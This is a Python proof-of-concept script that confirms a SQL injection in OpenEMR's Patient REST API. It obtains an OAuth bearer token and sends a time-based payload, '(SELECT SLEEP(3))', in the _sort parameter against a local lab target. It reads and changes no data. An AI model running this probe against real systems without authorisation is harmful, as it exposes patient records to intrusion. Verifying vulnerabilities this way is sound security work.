#!/usr/bin/env python3
"""
CVE-2026-24908 - OpenEMR < 8.0.0 Patient REST API SQL injection via _sort (benign confirm)

The Patient REST API uses the user-supplied `_sort` field name directly in the ORDER BY clause
without identifier validation/escaping, so arbitrary SQL can be injected. Confirmed BENIGNLY
with a time-based probe (SELECT SLEEP) that reads/changes NO data: `_sort=(SELECT SLEEP(3))`
delays the response by several seconds (SLEEP evaluated per row in ORDER BY), while a normal
`_sort=lname` returns immediately.

Routed to 8081 (7.0.4.0, < 8.0.0). Uses the authorization_code bearer helper (playwright venv).
"""
import os, sys, time
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "src"))
import requests
requests.packages.urllib3.disable_warnings()
from oauth_login import get_bearer


def main():
    import argparse
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="http://localhost:8081")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default=os.environ.get("AMENDER_PASSWORD", "pass"))
    a, _ = ap.parse_known_args()
    r = get_bearer(a.target, a.user, a.password, scope="openid offline_access api:oemr user/patient.read")
    if not r["ok"]:
        print("[-] bearer failed:", r); return 3
    h = {"Authorization": "Bearer " + r["access_token"]}

    def timed(sortval):
        t = time.time()
        resp = requests.get(a.target + "/apis/default/api/patient", headers=h,
                            params={"_sort": sortval}, verify=False, timeout=60)
        return time.time() - t, resp.status_code

    base_t, base_c = timed("lname")
    inj_t, inj_c = timed("(SELECT SLEEP(3))")
    delta = inj_t - base_t
    print(f"[proof] _sort=lname -> {base_t:.2f}s (http {base_c}); "
          f"_sort=(SELECT SLEEP(3)) -> {inj_t:.2f}s (http {inj_c}); delta={delta:.2f}s")
    if delta >= 2.5:
        print("[+] CVE-2026-24908 CONFIRMED - _sort is injected into ORDER BY unsanitized; a "
              "benign SELECT SLEEP delayed the response (time-based SQLi). No data read or changed.")
        return 0
    print("[-] not confirmed"); return 2


if __name__ == "__main__":
    sys.exit(main())
